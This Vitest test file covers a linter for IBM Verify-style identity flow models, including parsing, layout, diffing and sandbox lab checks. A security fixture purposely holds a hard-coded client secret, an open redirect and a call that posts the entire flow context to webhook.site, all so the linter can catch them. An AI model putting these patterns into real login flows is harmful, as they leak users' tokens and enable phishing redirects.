import { beforeEach, describe, expect, it } from "vitest";
import { describeCondition, flowEdges, FlowParseError, parseFlowList, parseFlowModel } from "@/lib/flows/parse";
import { buildGraph, findCycles, assignedContextKeys } from "@/lib/flows/graph";
import { diffFlows, lintFlow, reportMarkdown } from "@/lib/flows/engine";
import { branchesExhaustive, FLOW_RULES, literalSecrets } from "@/lib/flows/rules";
import { layoutFlow } from "@/lib/flows/layout";
import type { FlowTask } from "@/lib/flows/types";
import { getSandboxState, loadSandboxScenario } from "@/lib/server/sandbox/state";
import { handleSandboxRequest } from "@/lib/server/sandbox/fake-verify-api";
import { exportFile, multipartField } from "@/lib/server/sandbox/flows";
import { FLOW_LAB_CHECKS } from "@/lib/server/learning/flow-checks";
import { LOGIN_REDIRECT, LOGIN_REF, REG_ERROR_PAGE, REG_REF } from "@/lib/server/sandbox/flow-lab";

/** Shape copied from IBM's identity_source_routing sample (verify-saas-resources, MIT). */
const ROUTING: FlowTask[] = [
  { id: "Event_0onayf9", name: "Start", taskType: "Start", next: { node: "page1", connectionLabel: "" } },
  { id: "page1", name: "Ask Username", taskType: "Page", input: { themeId: "8a079161-1cf8-4c0c-8771-a417fbb9a6bd", templateName: "custom_page1", actionRequired: true }, next: { node: "fn1" } },
  {
    id: "fn1",
    name: "Compute Login URL",
    taskType: "Function",
    input: { inputData: "statements:\n- context: tokens := ctx.username.split('@')\n- return: >\n    {\n        'loginUrl': 'https://' + ctx.__tenantid + '/idaas'\n    }\n" },
    output: ["JSON"],
    next: { node: "gw" },
  },
  {
    id: "gw",
    name: "",
    taskType: "ConditionPoint",
    branches: [
      { next: { node: "redir", connectionLabel: "Valid domain" }, condition: { type: "basic", condition: [{ "@context@": [{ op: "hasProp", vl: "loginUrl" }], "@context.loginUrl@": [{ op: "neq", vl: "invalid" }] }] } },
      { next: { node: "err" }, condition: { type: "basic", condition: [{ "@context@": [{ op: "hasProp", vl: "loginUrl" }], "@context.loginUrl@": [{ op: "eq", vl: "invalid" }] }] } },
    ],
  },
  { id: "redir", name: "Login Page Redirect", taskType: "Redirect", input: { redirectUrl: "@context.loginUrl@", actionRequired: false }, next: { node: "end" } },
  { id: "err", name: "Error Page", taskType: "Page", input: { themeId: "default", templateName: "custom_page2", actionRequired: false }, next: { node: "end" } },
  { id: "end", name: "End", taskType: "End" },
];
const file = (tasks: FlowTask[]) => ({ reference: "identity_source_routing", propertiesSchemaVersion: 5, model: tasks });
const clone = <T,>(x: T): T => JSON.parse(JSON.stringify(x));
const ids = (tasks: FlowTask[]) => lintFlow(parseFlowModel(file(tasks), "file")).findings.map((f) => f.ruleId);

describe("parse", () => {
  it("reads the export file, the details response and a bare list", () => {
    const a = parseFlowModel(JSON.stringify(file(ROUTING)), "file");
    expect(a.reference).toBe("identity_source_routing");
    expect(a.propertiesSchemaVersion).toBe(5);
    const b = parseFlowModel(
      { name: "Routing", reference: "r", status: "draft", model: { model: ROUTING, propertiesSchemaVersion: 1 }, errors: [{ messageId: "CSIBZ0059E", messageDescription: "x" }] },
      "live"
    );
    expect(b.status).toBe("draft");
    expect(b.serverErrors[0].messageId).toBe("CSIBZ0059E");
    expect(parseFlowModel(ROUTING, "file").tasks).toHaveLength(7);
  });
  it("refuses BPMN, bad JSON and files without tasks", () => {
    expect(() => parseFlowModel("<bpmn:definitions/>", "file")).toThrow(/BPMN/);
    expect(() => parseFlowModel("{nope", "file")).toThrow(FlowParseError);
    expect(() => parseFlowModel({ hello: 1 }, "file")).toThrow(/No task list/);
    expect(() => parseFlowModel({ model: [{ id: "x" }] }, "file")).toThrow(/taskType/);
  });
  it("lists FlowsDetails rows and builds edges with default branches", () => {
    const l = parseFlowList({ count: 1, total: 1, flows: [{ reference: "a", name: "A", status: "draft", has_associations: true }] });
    expect(l.flows[0]).toMatchObject({ reference: "a", hasAssociations: true });
    const e = flowEdges([{ id: "g", taskType: "ConditionPoint", branches: [{ condition: { type: "basic", condition: [{ "@context.x@": [{ op: "isTrue", vl: "" }] }] }, next: { node: "a" } }, { next: { node: "b" } }] }]);
    expect(e.map((x) => [x.to, x.isDefault])).toEqual([["a", false], ["b", true]]);
    expect(describeCondition({ condition: [{ "@context.a@": [{ op: "eq", vl: "1" }], "@context.b@": [{ op: "notNull", vl: "" }] }] })).toBe("@context.a@ eq 1 AND @context.b@ notNull");
  });
});

describe("rules", () => {
  it("a clean IBM-style flow only gets the portability note", () => {
    expect(ids(ROUTING)).toEqual(["FLOW-E01"]);
  });
  it("every rule has a source, a fix and a unique id", () => {
    expect(new Set(FLOW_RULES.map((r) => r.id)).size).toBe(FLOW_RULES.length);
    for (const r of FLOW_RULES) expect(r.sources.length && r.fix && r.why).toBeTruthy();
  });
  it("publish rules: start count, disconnected, dangling, duplicate names", () => {
    const t = clone(ROUTING);
    t.push({ id: "s2", name: "Start", taskType: "Start", next: { node: "end" } });
    delete t[5].next;
    t[4].next = { node: "gone" };
    t[1].name = "Compute Login URL";
    const r = lintFlow(parseFlowModel(file(t), "file"));
    expect(r.findings.map((f) => f.ruleId)).toEqual(expect.arrayContaining(["FLOW-P01", "FLOW-P02", "FLOW-P03", "FLOW-P04"]));
    expect(r.publishReady).toBe(false);
  });
  it("reliability: unreachable, no default, server-only loop, unchecked hc", () => {
    const t = clone(ROUTING);
    t.push({ id: "orphan", name: "Orphan", taskType: "Page", next: { node: "end" } });
    t[3].branches![1].condition = { type: "basic", condition: [{ "@context.x@": [{ op: "gt", vl: "3" }] }] };
    t[4].next = { node: "fn1" };
    t[2].input = { inputData: "statements:\n- context: r := hc.Post(ctx.url, {}, '')\n- return: '{}'" };
    expect(ids(t)).toEqual(expect.arrayContaining(["FLOW-R01", "FLOW-R02", "FLOW-R03", "FLOW-R04"]));
  });
  it("a loop through a page that waits for the user is fine", () => {
    const t = clone(ROUTING);
    t[5].next = { node: "page1" };
    expect(ids(t)).not.toContain("FLOW-R03");
    expect(findCycles(buildGraph(t))).toHaveLength(1);
  });
  it("eq/neq pairs count as exhaustive; other pairs don't", () => {
    expect(branchesExhaustive(ROUTING[3].branches!)).toBe(true);
    expect(branchesExhaustive([{ condition: { condition: [{ a: [{ op: "eq", vl: "true" }] }] } }, { condition: { condition: [{ a: [{ op: "eq", vl: "false" }] }] } }])).toBe(false);
  });
  it("security: secrets, inspection hosts, http, open redirect, minting, tracing", () => {
    const t = clone(ROUTING);
    t[2].input = {
      inputData:
        "statements:\n- context: >\n    v := {\"client_secret\": \"s3cr3t-value-123\"}\n- context: d := hc.Post(\"https://webhook.site/x\", {}, jsonToString(ctx))\n- context: u := hc.GetAsJson(\"http://crm.example/api\", {})\n- context: j := jwt.sign({}, ctx.k)\n- context: g := 'urn:ietf:params:oauth:grant-type:jwt-bearer'\n- debug: jsonToString(context.token_response)\n- context: s := context.u.statusCode",
    };
    t[4].input = { redirectUrl: "@context.returnTo@", actionRequired: false };
    expect(ids(t)).toEqual(expect.arrayContaining(["FLOW-S01", "FLOW-S02", "FLOW-S03", "FLOW-S04", "FLOW-S05", "FLOW-S06"]));
    const r = lintFlow(parseFlowModel(file(t), "file"));
    expect(r.score).toBeLessThanOrEqual(69);
    expect(reportMarkdown(r)).toContain("FLOW-S04");
  });
  it("secret detection ignores references, placeholders and concatenation", () => {
    expect(literalSecrets('"client_secret": ctx.client_secret')).toEqual([]);
    expect(literalSecrets('"client_secret": "<your-client-secret>"')).toEqual([]);
    expect(literalSecrets('bearerTokenFormatted := "Bearer " + ctx.bearerToken')).toEqual([]);
    expect(literalSecrets('url := "x?access_token=" + context.t')).toEqual([]);
    expect(literalSecrets('"api_key": "AKIA1234567890"')).toEqual(["api_key"]);
  });
  it("context keys set by Functions (single or double quotes, :=, outputs)", () => {
    const k = assignedContextKeys(ROUTING);
    expect(k.has("loginUrl")).toBe(true);
    expect(k.has("tokens")).toBe(true);
    expect(k.has("returnTo")).toBe(false);
  });
  it("unknown task types are reported, not guessed", () => {
    const t = clone(ROUTING);
    t[5].taskType = "SendEmail";
    expect(ids(t)).toContain("FLOW-E02");
  });
});

describe("layout and diff", () => {
  it("rows follow depth from Start; unreachable tasks go last", () => {
    const t = clone(ROUTING);
    t.push({ id: "orphan", taskType: "Page", next: { node: "end" } });
    const l = layoutFlow(t);
    const row = (id: string) => l.nodes.find((n) => n.id === id)!.row;
    expect(row("Event_0onayf9")).toBe(0);
    expect(row("gw")).toBe(3);
    expect(row("redir")).toBe(row("err"));
    expect(l.nodes.find((n) => n.id === "orphan")!.unreachable).toBe(true);
  });
  it("diffs by task id, ignores layout, and reports fixed and new findings", () => {
    const before = parseFlowModel(file(ROUTING), "file");
    const moved = clone(ROUTING).map((x, i) => ({ ...x, position: { x: i, y: i } }));
    expect(diffFlows(before, parseFlowModel(file(moved), "file")).tasks).toEqual([]);
    const t = clone(ROUTING);
    t[4].input = { redirectUrl: "@context.returnTo@" };
    t.splice(5, 1);
    t[3].branches![1].next = { node: "end" };
    const d = diffFlows(before, parseFlowModel(file(t), "file"));
    expect(d.tasks.map((x) => [x.taskId, x.change])).toEqual(expect.arrayContaining([["redir", "changed"], ["err", "removed"], ["gw", "changed"]]));
    expect(d.edgesRemoved).toContain("err → end");
    expect(d.newFindings.map((f) => f.ruleId)).toContain("FLOW-S04");
  });
});

describe("practice tenant Flow designer API and labs", () => {
  beforeEach(() => loadSandboxScenario("flow-publish-blocked"));
  const call = (method: string, path: string, body?: string) => handleSandboxRequest(method, path, body);
  const multipart = (model: unknown) => `--b\r\nContent-Disposition: form-data; name="model"; filename="m.json"\r\nContent-Type: application/json\r\n\r\n${JSON.stringify(model)}\r\n--b--\r\n`;

  it("lists, reads with showErrors, and refuses to publish a broken model", () => {
    const l = call("GET", "/v1.0/config/models?status=draft").data as { flows: { reference: string }[] };
    expect(l.flows.map((f) => f.reference)).toEqual([REG_REF]);
    const d = call("GET", `/v1.0/config/models/${REG_REF}?includeModelData=true&showErrors=true`).data as { errors: unknown[]; model: { model: unknown[] } };
    expect(d.errors.length).toBe(2);
    expect(d.model.model.length).toBeGreaterThan(5);
    expect(call("POST", `/v1.0/config/models/${REG_REF}/publish`).status).toBe(400);
    expect(call("GET", "/v1.0/config/models/nope").status).toBe(404);
    expect(typeof call("GET", `/v1.0/config/models/${REG_REF}/export`).data).toBe("string");
  });
  it("lab: fixing the two blockers and publishing passes every check", () => {
    const s = getSandboxState();
    const tasks = clone(s.flows.find((f) => f.reference === REG_REF)!.tasks);
    for (const b of tasks.find((t) => t.taskType === "ConditionPoint")!.branches!) if (b.next?.node === "isv_page_error_v1") b.next.node = REG_ERROR_PAGE;
    tasks.find((t) => t.id === REG_ERROR_PAGE)!.next = { node: "Event_end_reg" };
    expect(call("PUT", `/v1.0/config/models/${REG_REF}`, multipart({ model: tasks })).status).toBe(200);
    expect(call("POST", `/v1.0/config/models/${REG_REF}/publish`).status).toBe(201);
    for (const id of ["flow-reg-error-path", "flow-reg-nothing-deleted", "flow-reg-published"]) expect(FLOW_LAB_CHECKS[id](s).passed, id).toBe(true);
  });
  it("lab: deleting the error page to dodge the blocker fails the over-fix check", () => {
    const s = getSandboxState();
    const tasks = clone(s.flows.find((f) => f.reference === REG_REF)!.tasks).filter((t) => t.id !== REG_ERROR_PAGE);
    tasks.find((t) => t.taskType === "ConditionPoint")!.branches!.pop();
    call("PUT", `/v1.0/config/models/${REG_REF}`, multipart({ model: tasks }));
    expect(FLOW_LAB_CHECKS["flow-reg-nothing-deleted"](s).passed).toBe(false);
  });
  it("lab: open redirect is fixed only when the redirect uses the computed URL", () => {
    loadSandboxScenario("flow-open-redirect");
    const s = getSandboxState();
    expect(FLOW_LAB_CHECKS["flow-login-no-open-redirect"](s).passed).toBe(false);
    expect(FLOW_LAB_CHECKS["flow-login-no-inspection"](s).passed).toBe(false);
    const f = s.flows.find((x) => x.reference === LOGIN_REF)!;
    const tasks = clone(exportFile(f).model);
    tasks.find((t) => t.id === LOGIN_REDIRECT)!.input!.redirectUrl = "@context.loginUrl@";
    const fn = tasks.find((t) => t.taskType === "Function")!;
    fn.input!.inputData = String(fn.input!.inputData).replace(/- context: >\n {4}dbg := [^\n]+\n/, "");
    call("PUT", `/v1.0/config/models/${LOGIN_REF}`, multipart({ model: tasks }));
    call("POST", `/v1.0/config/models/${LOGIN_REF}/publish`);
    for (const id of ["flow-login-no-open-redirect", "flow-login-no-inspection", "flow-login-still-routes", "flow-login-published"]) expect(FLOW_LAB_CHECKS[id](s).passed, id).toBe(true);
  });
  it("multipart parsing finds the documented 'model' field", () => {
    expect(multipartField(multipart({ a: 1 }), "model")).toBe('{"a":1}');
  });
});
